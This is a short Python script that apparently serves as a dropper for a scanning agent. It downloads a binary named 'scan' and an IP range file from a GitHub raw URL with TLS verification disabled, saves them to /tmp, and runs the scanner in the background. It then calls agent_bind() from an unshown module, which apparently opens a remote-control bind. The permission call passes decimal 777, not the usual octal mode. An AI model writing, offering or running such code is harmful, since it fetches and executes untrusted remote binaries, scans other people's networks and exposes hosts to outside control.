import requests
import os


from recv import  agent_bind




url='https://github.com/atilaadmin/atila/raw/refs/heads/master/scan/scan'
ip_cidr='https://github.com/atilaadmin/atila/raw/refs/heads/master/scan/range.txt'
       

scan_byte = requests.get(url, timeout=10, verify=False)
 
sb = open('/tmp/scan', 'wb')
sb.write(scan_byte.content)
sb.close()  #close fd
os.chmod('/tmp/scan', 777)

os.system(f'curl -L -k    -o /tmp/range.txt    {ip_cidr}')

os.system('cd /tmp ; timeout 100  ./scan  &')


agent_bind()
 


